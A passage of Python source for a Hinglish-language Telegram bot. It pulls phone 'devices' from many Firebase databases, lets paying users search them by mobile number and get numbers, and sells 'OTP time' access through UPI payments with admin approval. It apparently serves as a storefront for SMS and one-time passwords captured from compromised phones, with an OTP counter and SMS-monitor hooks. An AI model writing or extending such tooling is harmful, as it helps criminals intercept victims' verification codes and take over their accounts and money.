            "📸 <b>Sᴛᴇᴘ 2/2 — Pᴀʏᴍᴇɴᴛ Sᴄʀᴇᴇɴsʜᴏᴛ</b>\n"
            "Aʙ ᴀᴘɴᴀ ᴘᴀʏᴍᴇɴᴛ sᴄʀᴇᴇɴsʜᴏᴛ <b>Pʜᴏᴛᴏ</b> ᴋᴇ ʀᴏᴏᴘ ᴍᴇɪɴ ʙʜᴇᴊᴇɪɴ:",
            parse_mode="HTML",
        )
        return

    if step == "dep_ss":
        await msg.reply_text(
            "❌ <b>Sᴄʀᴇᴇɴsʜᴏᴛ ɴᴀʜɪ ᴍɪʟᴀ!</b>\n\n"
            "Dᴇᴘᴏsɪᴛ sᴜʙᴍɪᴛ ᴋᴀʀɴᴇ ᴋᴇ ʟɪʏᴇ ᴘᴀʏᴍᴇɴᴛ ᴋᴀ <b>Pʜᴏᴛᴏ / Sᴄʀᴇᴇɴsʜᴏᴛ</b> ʙʜᴇᴊᴇɪɴ.",
            parse_mode="HTML",
        )
        return

    if step == "search_number_input":
        context.user_data.pop("ma_step", None)
        digits = re.sub(r"\D", "", text)[-10:]
        await refresh_all_firebase_devices()
        devices = dict(global_device_cache.get("devices") or {})
        matches = [(k, v) for k, v in devices.items() if digits and digits in str(v.get("phone", ""))]
        if not matches:
            await msg.reply_text(f"❌ No online device found for <code>{html_escape(digits or text)}</code>.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_home_btn()]))
            return
        lines = [f"🔍 <b>Matches for <code>{html_escape(digits)}</code>:</b>"]
        for did, info in matches[:10]:
            lines.append(f"• <code>{html_escape(str(info.get('real_cid', did)))}</code> ({info.get('fb_tag')}) — <code>{info.get('phone')}</code>")
        await msg.reply_text("\n".join(lines), parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_home_btn()]))
        return

    if step == "redeem_gift_code":
        context.user_data.pop("ma_step", None)
        code = text.strip().upper()
        info = GIFT_CODES_DB.get(code)
        if not isinstance(info, dict) or not info.get("active", True) or int(info.get("uses_left", 0)) <= 0:
            await msg.reply_text("❌ <b>Invalid ya expired Gift Code!</b>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_home_btn()]))
            return
        secs = int(info.get("seconds", 600))
        grant_access(uid, secs)
        info["uses_left"] = int(info.get("uses_left", 1)) - 1
        _save_gift_codes()
        _ensure_user_record(uid).setdefault("history", []).append(f"Redeemed {code} (+{info.get('label', 'Access')})")
        _save_referral_db()
        await msg.reply_text(
            f"✅ <b>Gift Code Redeemed!</b>\n🎁 <b>Access:</b> <code>+{html_escape(str(info.get('label', 'Time')))}</code>\n⏳ <b>Remaining:</b> {format_remaining_time(uid)}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_home_btn()]),
        )
        return

    if step == "submit_private_db_url":
        context.user_data.pop("ma_step", None)
        url = normalize_fb_url(text)
        if not url:
            await msg.reply_text("❌ Invalid Firebase URL. Example: <code>https://xxx-default-rtdb.firebaseio.com</code>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_home_btn()]))
            return
        req_id = f"PDB{int(time.time())}{random.randint(10, 99)}"
        user = update.effective_user
        PRIVATE_DB_DATA["pending"][req_id] = {
            "req_id": req_id,
            "uid": uid,
            "username": user.username or "",
            "first_name": user.first_name or "User",
            "url": url,
            "time": datetime.now().strftime("%d-%m-%Y %I:%M %p"),
            "status": "pending",
        }
        _save_private_db()
        await msg.reply_text(
            f"✅ <b>Private DB Request Submitted!</b>\n🆔 <b>ID:</b> <code>{req_id}</code>\n⏳ Admin review ke baad aapko notification mil jayega.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_home_btn()]),
        )
        ulink = format_user_profile_link(uid, user.username or "", user.first_name or "User")
        admin_kb = InlineKeyboardMarkup([
            [
                styled_button("✅ APPROVE", f"pdb_app:{req_id}", "success"),
                styled_button("❌ REJECT", f"pdb_rej:{req_id}", "danger"),
            ]
        ])
        for adm in ADMIN_IDS:
            try:
                await context.bot.send_message(
                    chat_id=adm,
                    text=(
                        "📥 <b>New Private Firebase Request</b>\n\n"
                        f"🆔 <b>Req ID:</b> <code>{req_id}</code>\n"
                        f"👤 <b>User:</b> {ulink} (<code>{uid}</code>)\n"
                        f"🔗 <b>URL:</b> <code>{html_escape(url)}</code>"
                    ),
                    parse_mode="HTML",
                    reply_markup=admin_kb,
                )
            except Exception:
                pass
        return

    if uid not in ADMIN_IDS:
        return

    if step == "fb_add_url":
        context.user_data.pop("ma_step", None)
        url = normalize_fb_url(text)
        if not url:
            await msg.reply_text("❌ Invalid Firebase URL.", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        if any(u == url for u, _ in global_fb_list):
            await msg.reply_text("⚠️ Already added.", reply_markup=admin_panel_kb())
            return
        if len(global_fb_list) >= MAX_FIREBASES:
            await msg.reply_text(f"❌ Max {MAX_FIREBASES}.", reply_markup=admin_panel_kb())
            return
        status_msg = await msg.reply_text("⏳ Validating Firebase...")
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
        try:
            clients, _ = await _try_fetch_clients(session, url)
            ok = bool(clients)
        finally:
            await session.close()
        if not ok:
            await status_msg.edit_text("❌ FIREBASE DEAD / empty.", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        new_tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((url, new_tag))
        _save_global_firebases()
        await refresh_global_device_cache()
        online, offline = await fetch_counts_from_one(url, new_tag)
        await status_msg.edit_text(
            f"✅ *Firebase Added*\n\n🔗 `{new_tag}`\n🟢 Online: `{online}`\n🔴 Offline: `{offline}`\n📊 Panels: {len(global_fb_list)}/{MAX_FIREBASES}",
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(),
        )
        return

    if step == "ma_single_input":
        context.user_data.pop("ma_step", None)
        parts = text.split()
        if len(parts) != 2:
            await msg.reply_text("❌ Format: <code>USER_ID TIME</code> (jaise <code>123456789 15m</code>)", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        try:
            t_uid = int(parts[0])
        except ValueError:
            await msg.reply_text("❌ Invalid USER_ID.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        parsed = parse_duration_token(parts[1])
        if not parsed:
            await msg.reply_text("❌ Invalid duration. Use 30s, 15m, 1h, 7d, 1mo, -1h, =1h, 0.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        op, secs, lbl = parsed
        _update_user_access_time(t_uid, op, secs)
        _log_admin_act("SINGLE_ACCESS", f"{t_uid} {op}{lbl}")
        await msg.reply_text(
            f"✅ <b>User Access Updated</b>\n👤 <b>User:</b> <code>{t_uid}</code>\n⏳ <b>New Access:</b> {format_remaining_time(t_uid)}",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if step == "quick_pts":
        context.user_data.pop("ma_step", None)
        parts = text.split()
        if len(parts) != 2:
            await msg.reply_text("❌ Format: <code>USER_ID POINTS</code> (e.g. <code>123456789 20</code> or <code>123456789 -10</code>)", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        try:
            t_uid = int(parts[0])
            pts = int(parts[1])
        except ValueError:
            await msg.reply_text("❌ Invalid numbers.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        add_user_points(t_uid, pts)
        await msg.reply_text(f"✅ User <code>{t_uid}</code> points: <code>{get_user_points(t_uid)}</code>", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if step == "quick_broadcast":
        context.user_data.pop("ma_step", None)
        sent = failed = 0
        for u in list(known_users):
            try:
                await context.bot.send_message(chat_id=u, text=text, parse_mode="HTML")
                sent += 1
            except Exception:
                failed += 1
        await msg.reply_text(f"📢 Broadcast done.\n✅ Sent: <code>{sent}</code> | ❌ Failed: <code>{failed}</code>", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if step == "quick_add_fj":
        context.user_data.pop("ma_step", None)
        ch = text.strip()
        if ch.startswith("https://t.me/"):
            ch = "@" + ch.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
        if not re.fullmatch(r"@[A-Za-z0-9_]{5,32}", ch):
            await msg.reply_text("❌ Valid @username bhejein.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        REQUIRED_CHANNELS.append({"id": ch, "label": ch, "url": f"https://t.me/{ch.lstrip('@')}"})
        _save_channels()
        await msg.reply_text(f"✅ Added Force Join: <code>{html_escape(ch)}</code>", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if step == "quick_manage_admin":
        context.user_data.pop("ma_step", None)
        try:
            aid = int(text.strip())
        except ValueError:
            await msg.reply_text("❌ Valid numeric User ID bhejein.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        if aid in ADMIN_IDS and aid != ADMIN_ID:
            ADMIN_IDS.remove(aid)
            await msg.reply_text(f"➖ Removed admin <code>{aid}</code>.", parse_mode="HTML", reply_markup=admin_panel_kb())
        else:
            ADMIN_IDS.add(aid)
            await msg.reply_text(f"➕ Added admin <code>{aid}</code>.", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if step == "quick_search_user":
        context.user_data.pop("ma_step", None)
        try:
            suid = int(text.strip())
        except ValueError:
            await msg.reply_text("❌ Valid numeric User ID bhejein.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        rec = _ensure_user_record(suid)
        await msg.reply_text(
            f"🔎 <b>User Info</b>\n🆔 ID: <code>{suid}</code>\n⏳ Access: {format_remaining_time(suid)}\n💎 Points: <code>{get_user_points(suid)}</code>\n👥 Referrals: <code>{rec.get('referral_count', 0)}</code>",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if step == "quick_ban":
        context.user_data.pop("ma_step", None)
        try:
            buid = int(text.strip())
        except ValueError:
            await msg.reply_text("❌ Valid numeric User ID bhejein.", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        if buid in banned_users:
            banned_users.discard(buid)
            await msg.reply_text(f"🟢 Unbanned <code>{buid}</code>.", parse_mode="HTML", reply_markup=admin_panel_kb())
        else:
            banned_users.add(buid)
            await msg.reply_text(f"🔴 Banned <code>{buid}</code>.", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if step == "quick_refer_set":
        global REFERRAL_MINUTES, REFERRAL_SECONDS
        context.user_data.pop("ma_step", None)
        try:
            mins = int(text.strip())
            if mins <= 0:
                raise ValueError()
        except ValueError:
            await msg.reply_text("❌ Positive minutes likhein (e.g. <code>15</code>).", parse_mode="HTML", reply_markup=_build_submenu_kb("refer"))
            return
        REFERRAL_MINUTES = mins
        REFERRAL_SECONDS = mins * 60
        await msg.reply_text(f"✅ Refer time updated to <code>{REFERRAL_MINUTES}m</code>.", parse_mode="HTML", reply_markup=_build_submenu_kb("refer"))
        return

    if step == "gw_s1_name":
        context.user_data["gw_code"] = text.strip().upper()
        context.user_data["ma_step"] = "gw_s2_dur"
        await msg.reply_text("⏳ <b>Step 2:</b> Duration bhejein (jaise <code>1h</code> ya <code>30m</code>):", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
        return

    if step == "gw_s2_dur":
        parsed = parse_duration_token(text)
        if not parsed or parsed[1] <= 0:
            await msg.reply_text("❌ Valid duration bhejein (jaise <code>1h</code>).", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
            return
        context.user_data["gw_dur"] = parsed
        context.user_data["ma_step"] = "gw_s3_uses"
        await msg.reply_text("👥 <b>Step 3:</b> Max claims/uses number bhejein (jaise <code>10</code>):", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
        return

    if step == "gw_s3_uses":
        context.user_data.pop("ma_step", None)
        try:
            uses = max(1, int(text.strip()))
        except ValueError:
            uses = 1
        code = context.user_data.pop("gw_code", "GIFT")
        _, secs, lbl = context.user_data.pop("gw_dur", ("+", 600, "10M"))
        GIFT_CODES_DB[code] = {"seconds": secs, "label": lbl, "uses_left": uses, "active": True}
        _save_gift_codes()
        await msg.reply_text(f"✅ Created gift code <code>{html_escape(code)}</code> (+{lbl}, {uses} uses).", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
        return

    if step and step.startswith("sub_in:"):
        sub_act = step.split(":", 1)[1]
        context.user_data.pop("ma_step", None)
        if sub_act == "mnt_msg":
            global MAINT_MSG
            MAINT_MSG = text
            _save_maintenance_mode()
            await msg.reply_text("✅ Maintenance message updated.", parse_mode="HTML", reply_markup=_build_submenu_kb("maint"))
            return
        if sub_act == "gc_search":
            inf = GIFT_CODES_DB.get(text.strip().upper())
            await msg.reply_text(f"🔍 Result: <code>{html_escape(str(inf or 'Not found'))}</code>", parse_mode="HTML", reply_markup=_build_submenu_kb("gift_codes"))
            return
        await msg.reply_text("✅ Action recorded.", parse_mode="HTML", reply_markup=admin_panel_kb())


async def handle_photo_upload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    step = context.user_data.get("ma_step")
    if step == "dep_ss" and update.message.photo:
        context.user_data.pop("ma_step", None)
        photo_id = update.message.photo[-1].file_id
        utr = context.user_data.get("pending_utr", "N/A")
        plan_key = context.user_data.get("pending_plan_key", "pts_40")
        plan_label = context.user_data.get("pending_plan_label", "45 Points (₹40)")
        user = update.effective_user
        uname = f"@{user.username}" if user.username else "none"
        caption = (
            "┌──『 💰 𝐍ᴇᴡ 𝐃ᴇᴘᴏsɪᴛ 𝐑ᴇǫᴜᴇsᴛ 』──┐\n\n"
            f"➤ 👤 <b>𝐔sᴇʀ 𝐈ᴅ ➜</b> <code>{uid}</code>\n"
            f"➤ 🏷 <b>𝐍ᴀᴍᴇ ➜</b> {html_escape(user.first_name or 'User')}\n"
            f"➤ 🔗 <b>𝐔sᴇʀɴᴀᴍᴇ ➜</b> {html_escape(uname)}\n"
            f"➤ 📦 <b>𝐏ʟᴀɴ ➜</b> {html_escape(plan_label)}\n"
            f"➤ 🧾 <b>𝐔ᴛʀ (10-𝐃ɪɢɪᴛ) ➜</b> <code>{html_escape(utr)}</code>\n\n"
            "└─────────────────────────┘"
        )
        adm_kb = InlineKeyboardMarkup([
            [
                styled_button("✅ 𝐀ᴘᴘʀᴏᴠᴇ", f"adm_dep_ok:{uid}:{plan_key}:{utr}", "success"),
                styled_button("❌ 𝐑ᴇᴊᴇᴄᴛ", f"adm_dep_no:{uid}:{utr}", "danger"),
            ]
        ])
        for adm in ADMIN_IDS:
            try:
                await context.bot.send_photo(
                    chat_id=adm,
                    photo=photo_id,
                    caption=caption,
                    parse_mode="HTML",
                    reply_markup=adm_kb,
                )
            except Exception:
                pass
        await update.message.reply_text(
            f"✅ <b>Pᴀʏᴍᴇɴᴛ Rᴇǫᴜᴇsᴛ Sᴜʙᴍɪᴛ Hᴏ Gᴀʏɪ!</b>\n\n"
            f"🧾 <b>UTR:</b> <code>{html_escape(utr)}</code>\n"
            "⏳ Aᴅᴍɪɴ sᴄʀᴇᴇɴsʜᴏᴛ ᴀᴜʀ UTR ᴠᴇʀɪғʏ ᴋᴀʀᴋᴇ Aᴘᴘʀᴏᴠᴇ / Rᴇᴊᴇᴄᴛ ᴋᴀʀ ᴅᴇɢᴀ.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_home_btn()]),
        )
        return
    if uid not in ADMIN_IDS:
        return
    step = context.user_data.get("ma_step")
    if step not in ("await_welcome_photo", "await_number_photo") or not update.message.photo:
        return
    context.user_data.pop("ma_step", None)
    file_obj = await update.message.photo[-1].get_file()
    if step == "await_welcome_photo":
        await file_obj.download_to_drive(WELCOME_IMG_FILE)
        IMG_SETTINGS["welcome_enabled"] = True
        _save_img_settings()
        await update.message.reply_text("✅ Start / Menu image saved!", reply_markup=fresh_banner_kb())
    else:
        await file_obj.download_to_drive(NUMBER_IMG_FILE)
        IMG_SETTINGS["number_enabled"] = True
        _save_img_settings()
        await update.message.reply_text("✅ Number image saved!", reply_markup=fresh_banner_kb())


# ============================================================
# CALLBACK QUERY HANDLER
# ============================================================
async def all_callbacks_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global PREMIUM_EMOJI_ENABLED, maintenance_mode, captcha_enabled
    global REFERRAL_MINUTES, REFERRAL_SECONDS, REFERRAL_POINTS, global_fb_list

    q = update.callback_query
    if not q:
        return
    uid = q.from_user.id
    chat_id = q.message.chat_id
    data = q.data or ""
    username = q.from_user.username or ""
    first_name = q.from_user.first_name or "User"
    touch_sms_monitor(uid)

    if data == "noop":
        await q.answer()
        return

    if data == "force_verify":
        await q.answer()
        if await _is_user_joined_all(context.bot, uid):
            try:
                await q.message.delete()
            except Exception:
                pass
            await _send_main_menu(context, chat_id, first_name, uid)
        else:
            await q.answer("❌ Pehle saare channels join karein!", show_alert=True)
        return

    if data == "menu_home":
        await q.answer()
        for k in ("user_action", "ma_step"):
            context.user_data.pop(k, None)
        try:
            await q.message.delete()
        except Exception:
            pass
        await _send_main_menu(context, chat_id, first_name, uid)
        return

    if data == "menu_search_num":
        await q.answer()
        if not await _require_access(update, context):
            return
        context.user_data["ma_step"] = "search_number_input"
        await q.message.reply_text("🔍 <b>10-ᴅɪɢɪᴛ ᴍᴏʙɪʟᴇ ɴᴜᴍʙᴇʀ ʟɪᴋʜ ᴋᴀʀ ʙʜᴇᴊᴇɪɴ:</b>", parse_mode="HTML")
        return

    PLAN_MAP = {
        "pts_40": ("points", 45, "45 Points (₹40)"),
        "pts_100": ("points", 110, "110 Points (₹100)"),
        "pts_200": ("points", 220, "200 Points [+20 Bonus] (₹200)"),
        "pts_500": ("points", 555, "500 Points [+55 Bonus] (₹500)"),
        "time_50": ("time", 90 * 60, "Time Access — ₹50 ➜ 1h 30m"),
        "time_100": ("time", 180 * 60, "Time Access — ₹100 ➜ 3h"),
        "time_200": ("time", 360 * 60, "Time Access — ₹200 ➜ 6h"),
        "time_550": ("time", 86400, "Time Access — ₹550 ➜ 1d"),
    }

    if data == "menu_buy_access":
        await q.answer()
        kb = InlineKeyboardMarkup([
            [
                styled_button("💎 𝐏ᴏɪɴᴛs 𝐀ᴄᴄᴇss", "dep_points", "success"),
                styled_button("⏳ 𝐓ɪᴍᴇ 𝐀ᴄᴄᴇss", "dep_time", "primary"),
            ],
            _home_btn(),
        ])
        text = (
            "┌──『 💎 𝐁ᴜʏ 𝐀ᴄᴄᴇss 』──┐\n\n"
            "✦ <b>Aᴘɴᴀ ᴀᴄᴄᴇss ᴛʏᴘᴇ ᴄʜᴜɴᴇɪɴ:</b>\n"
            f"• {pe('💎')} <b>Pᴏɪɴᴛs Aᴄᴄᴇss</b> — Bonus points packs\n"
            f"• {pe('⏳')} <b>Tɪᴍᴇ Aᴄᴄᴇss</b> — Unlimited timed access\n\n"
            "└─────────────────────────┘"
        )
        try:
            await q.edit_message_text(text, parse_mode="HTML", reply_markup=kb)
        except Exception:
            await q.message.reply_text(text, parse_mode="HTML", reply_markup=kb)
        return

    if data == "dep_points":
        await q.answer()
        kb = InlineKeyboardMarkup([
            [
                styled_button("💎 45 𝐏ᴛs — ₹40", "pay_info:pts_40", "success"),
                styled_button("💎 110 𝐏ᴛs — ₹100", "pay_info:pts_100", "success"),
            ],
            [styled_button("🔥 200 𝐏ᴛs (+20 𝐅ʀᴇᴇ) — ₹200", "pay_info:pts_200", "primary")],
            [styled_button("👑 500 𝐏ᴛs (+55 𝐅ʀᴇᴇ) — ₹500", "pay_info:pts_500", "primary")],
            [styled_button("⬅️ 𝐁ᴀᴄᴋ", "menu_buy_access", "danger")],
        ])
        await q.edit_message_text(
            "┌──『 💎 𝐏ᴏɪɴᴛs 𝐓ᴏᴘ-𝐔ᴘ 』──┐\n\n"
            "➤ 💰 <b>𝐑ᴀᴛᴇ ➜</b> <code>₹1 = 1 𝐏ᴏɪɴᴛ + 𝐁ᴏɴᴜs</code>\n"
            "➤ ⚡ <b>𝐌ɪɴɪᴍᴜᴍ ➜</b> <code>₹40 (45 𝐏ᴏɪɴᴛs)</code>\n\n"
            "└─────────────────────────┘",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if data == "dep_time":
        await q.answer()
        kb = InlineKeyboardMarkup([
            [
                styled_button("⏳ 1h 30m — ₹50", "pay_info:time_50", "success"),
                styled_button("⏳ 3h — ₹100", "pay_info:time_100", "success"),
            ],
            [
                styled_button("🔥 6h — ₹200", "pay_info:time_200", "primary"),
                styled_button("👑 1 Day — ₹550", "pay_info:time_550", "primary"),
            ],
            [styled_button("⬅️ 𝐁ᴀᴄᴋ", "menu_buy_access", "danger")],
        ])
        await q.edit_message_text(
            "┌──『 ⏳ 𝐓ɪᴍᴇ 𝐀ᴄᴄᴇss 』──┐\n\n"
            "✦ <b>Uɴʟɪᴍɪᴛᴇᴅ Oᴛᴘ Tɪᴍᴇ Pᴀᴄᴋs:</b>\n\n"
            "└─────────────────────────┘",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if data.startswith("pay_info:"):
        await q.answer()
        pkey = data.split(":", 1)[1]
        _, _, plabel = PLAN_MAP.get(pkey, ("points", 45, "45 Points (₹40)"))
        context.user_data["pending_plan_key"] = pkey
        context.user_data["pending_plan_label"] = plabel
        text = (
            "┌──『 💳 𝐏ᴀʏᴍᴇɴᴛ 𝐃ᴇᴛᴀɪʟs 』──┐\n\n"
            f"➤ 📦 <b>𝐏ʟᴀɴ ➜</b> {html_escape(plabel)}\n"
            f"➤ 🏦 <b>𝐔ᴘɪ 𝐈ᴅ ➜</b> <code>{UPI_ID}</code>\n\n"
            "1️⃣ Uᴘᴀʀ ᴅɪʏᴇ ɢᴀʏᴇ UPI ᴘᴀʀ ᴇxᴀᴄᴛ ᴀᴍᴏᴜɴᴛ ᴘᴀʏ ᴋᴀʀᴇɪɴ.\n"
            "2️⃣ Pᴀʏᴍᴇɴᴛ ᴋᴇ ʙᴀᴀᴅ ɴᴇᴇᴄʜᴇ ʙᴜᴛᴛᴏɴ ᴅᴀʙᴀ ᴋᴀʀ <b>10-ᴅɪɢɪᴛ UTR</b> ᴀᴜʀ <b>Sᴄʀᴇᴇɴsʜᴏᴛ</b> sᴜʙᴍɪᴛ ᴋᴀʀᴇɪɴ.\n\n"
            "└─────────────────────────┘"
        )
        kb = InlineKeyboardMarkup([
            [styled_button("✅ 𝐒ᴜʙᴍɪᴛ 𝐔ᴛʀ / 𝐒ᴄʀᴇᴇɴsʜᴏᴛ", "submit_utr", "success")],
            [styled_button("⬅️ 𝐁ᴀᴄᴋ", "menu_buy_access", "danger")],
        ])
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=kb)
        return

    if data == "submit_utr":
        await q.answer()
        context.user_data["ma_step"] = "dep_utr"
        await q.message.reply_text(
            "🧾 <b>Sᴛᴇᴘ 1/2 — 10-Dɪɢɪᴛ UTR Nᴜᴍʙᴇʀ</b>\n\n"
            "Apna exact <b>10-digit UTR</b> likh kar bhejein (bina space ke):",
            parse_mode="HTML",
        )
        return

    if data.startswith("adm_dep_ok:") and uid in ADMIN_IDS:
        await q.answer()
        _, t_uid_s, pkey, utr = data.split(":", 3)
        t_uid = int(t_uid_s)
        ptype, pval, plabel = PLAN_MAP.get(pkey, ("points", 45, "45 Points (₹40)"))
        if ptype == "time":
            grant_access(t_uid, pval)
            type_lbl = "𝐓ɪᴍᴇ 𝐀ᴄᴄᴇss"
        else:
            add_user_points(t_uid, pval)
            type_lbl = "𝐏ᴏɪɴᴛs 𝐓ᴏᴘ-𝐔ᴘ"
        ts = datetime.now().strftime("%d-%m-%Y | %I:%M %p")
        await context.bot.send_message(
            chat_id=t_uid,
            text=(
                "┌──『 🎉 𝐏ᴀʏᴍᴇɴᴛ 𝐀ᴘᴘʀᴏᴠᴇᴅ 』──┐\n\n"
                "➤ ✅ <b>𝐒ᴛᴀᴛᴜs ➜</b> <code>𝐕ᴇʀɪғɪᴇᴅ & 𝐀ᴘᴘʀᴏᴠᴇᴅ</code>\n"
                f"➤ 🏷 <b>𝐓ʏᴘᴇ ➜</b> {type_lbl}\n"
                f"➤ 📦 <b>𝐏ʟᴀɴ ➜</b> {html_escape(plabel)}\n"
                f"➤ 🧾 <b>𝐔ᴛʀ ➜</b> <code>{html_escape(utr)}</code>\n"
                f"➤ 🕒 <b>𝐓ɪᴍᴇ ➜</b> <code>{ts}</code>\n\n"
                "└─────────────────────────┘"
            ),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_home_btn()]),
        )
        await q.edit_message_caption(caption=(q.message.caption or "") + f"\n\n🟢 <b>APPROVED ({ts})</b>", parse_mode="HTML")
        return

    if data.startswith("adm_dep_no:") and uid in ADMIN_IDS:
        await q.answer()
        _, t_uid_s, utr = data.split(":", 2)
        t_uid = int(t_uid_s)
        ts = datetime.now().strftime("%d-%m-%Y | %I:%M %p")
        await context.bot.send_message(
            chat_id=t_uid,
            text=f"❌ <b>Payment Rejected</b>\n🧾 UTR: <code>{html_escape(utr)}</code>\nSahi 10-digit UTR aur screenshot ke saath dobara try karein.",
            parse_mode="HTML",
        )
        await q.edit_message_caption(caption=(q.message.caption or "") + f"\n\n🔴 <b>REJECTED ({ts})</b>", parse_mode="HTML")
        return

    if data == "menu_leaderboard":
        await q.answer()
        top = sorted(REFERRAL_DB.items(), key=lambda kv: int(kv[1].get("referral_count", 0)), reverse=True)[:10]
        lines = [f"{pe('🏆')} <b>𝐋ᴇᴀᴅᴇʀʙᴏᴀʀᴅ</b>\n"]
        for i, (k, v) in enumerate(top, 1):
            lines.append(f"{i}. <code>{k}</code> — {v.get('referral_count', 0)} refs | ₹{v.get('points', 0)}")
        await q.message.reply_text("\n".join(lines), parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_home_btn()]))
        return

    if data == "menu_stats":
        await q.answer()
        await q.message.reply_text(
            f"{pe('📊')} <b>𝐒ᴛᴀᴛs</b>\n\n"
            f"{pe('👥')} Users: <code>{len(known_users)}</code>\n"
            f"{pe('🔥')} Firebases: <code>{len(global_fb_list)}</code>\n"
            f"{pe('📨')} OTPs Sent: <code>{TOTAL_OTPS_SENT}</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_home_btn()]),
        )
        return

    if data.startswith("report:"):
        did = data.split(":", 1)[1]
        await q.answer("⚠️ Number reported to Admin!", show_alert=True)
        for adm in ADMIN_IDS:
            try:
                await context.bot.send_message(adm, f"⚠️ <b>Reported Number:</b> <code>{html_escape(did)}</code> by <code>{uid}</code>", parse_mode="HTML")
            except Exception:
                pass
        return

    if data == "menu_gift_code":
        await q.answer()
        context.user_data["ma_step"] = "redeem_gift_code"
        await q.message.reply_text("🎟️ <b>Aᴘɴᴀ Gɪғᴛ Cᴏᴅᴇ ʟɪᴋʜ ᴋᴀʀ ʙʜᴇᴊᴇɪɴ:</b>", parse_mode="HTML")
        return

    if data == "menu_refer":
        await q.answer()
        await q.message.reply_text(
            build_refer_caption(uid),
            parse_mode="HTML",
            reply_markup=refer_screen_kb(uid),
        )
        return

    if data == "menu_history":
        await q.answer()
        hist = _ensure_user_record(uid).get("history", [])[-15:]
        body = "\n".join(f"• {html_escape(str(x))}" for x in hist) if hist else "No history found yet."
        await q.message.reply_text(
            f"📜 <b>Aʟʟ Hɪsᴛᴏʀʏ</b>\n\n{body}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_home_btn()]),
        )
        return

    if data == "menu_private_db":
        await q.answer()
        kb = InlineKeyboardMarkup([
            [styled_button("🔥 𝐀ᴅᴅ 𝐏ʀɪᴠᴀᴛᴇ 𝐅ɪʀᴇʙᴀsᴇ", "pdb_submit", "success")],
            [styled_button("➊ 𝐒ᴜʙᴍɪᴛ 𝐅ɪʀᴇʙᴀsᴇ 𝐑ᴇǫᴜᴇsᴛ", "pdb_submit", "primary")],
            [styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger")],
        ])
        try:
            await q.edit_message_text(build_private_db_text(), parse_mode="HTML", reply_markup=kb)
        except Exception:
            await q.message.reply_text(build_private_db_text(), parse_mode="HTML", reply_markup=kb)
        return

    if data == "pdb_submit":
        await q.answer()
        context.user_data["ma_step"] = "submit_private_db_url"
        await q.message.reply_text(
            "🔥 <b>Private Firebase Request</b>\n\nApna Firebase Realtime Database URL bhejein:\nExample: <code>https://xxx-default-rtdb.firebaseio.com</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_home_btn()]),
        )
        return

    if data == "generate_number":
        await q.answer()
        if not await _require_access(update, context):
            return
        kb = InlineKeyboardMarkup([
            [styled_button("📱 𝐒ɪɴɢʟᴇ 𝐍ᴜᴍʙᴇʀ", "num_single", "success")],
            [
                styled_button("🔢 𝐌ᴜʟᴛɪ-𝐆ʀɪᴅ (2x)", "num_grid:0", "primary"),
                styled_button("🔟 𝐌ᴜʟᴛɪ-10 𝐍ᴜᴍʙᴇʀ", "num_multi10", "primary"),
            ],
            _home_btn(),
        ])
        text = (
            "┌──『 📱 𝐆ᴇᴛ 𝐍ᴜᴍʙᴇʀ 』──┐\n\n"
            "✦ <b>Aᴘɴᴀ ɴᴜᴍʙᴇʀ ᴍᴏᴅᴇ ᴄʜᴜɴᴇɪɴ:</b>\n"
            "• <b>Single Number</b> — 1 active number\n"
            "• <b>Multi-Grid</b> — 2-column browse list\n"
            "• <b>Multi-10</b> — 10 numbers ek saath\n\n"
            "└─────────────────────────┘"
        )
        try:
            await q.edit_message_text(text, parse_mode="HTML", reply_markup=kb)
        except Exception:
            await q.message.reply_text(text, parse_mode="HTML", reply_markup=kb)
        return

    if data == "num_single":
        await q.answer()
        if await _require_access(update, context):
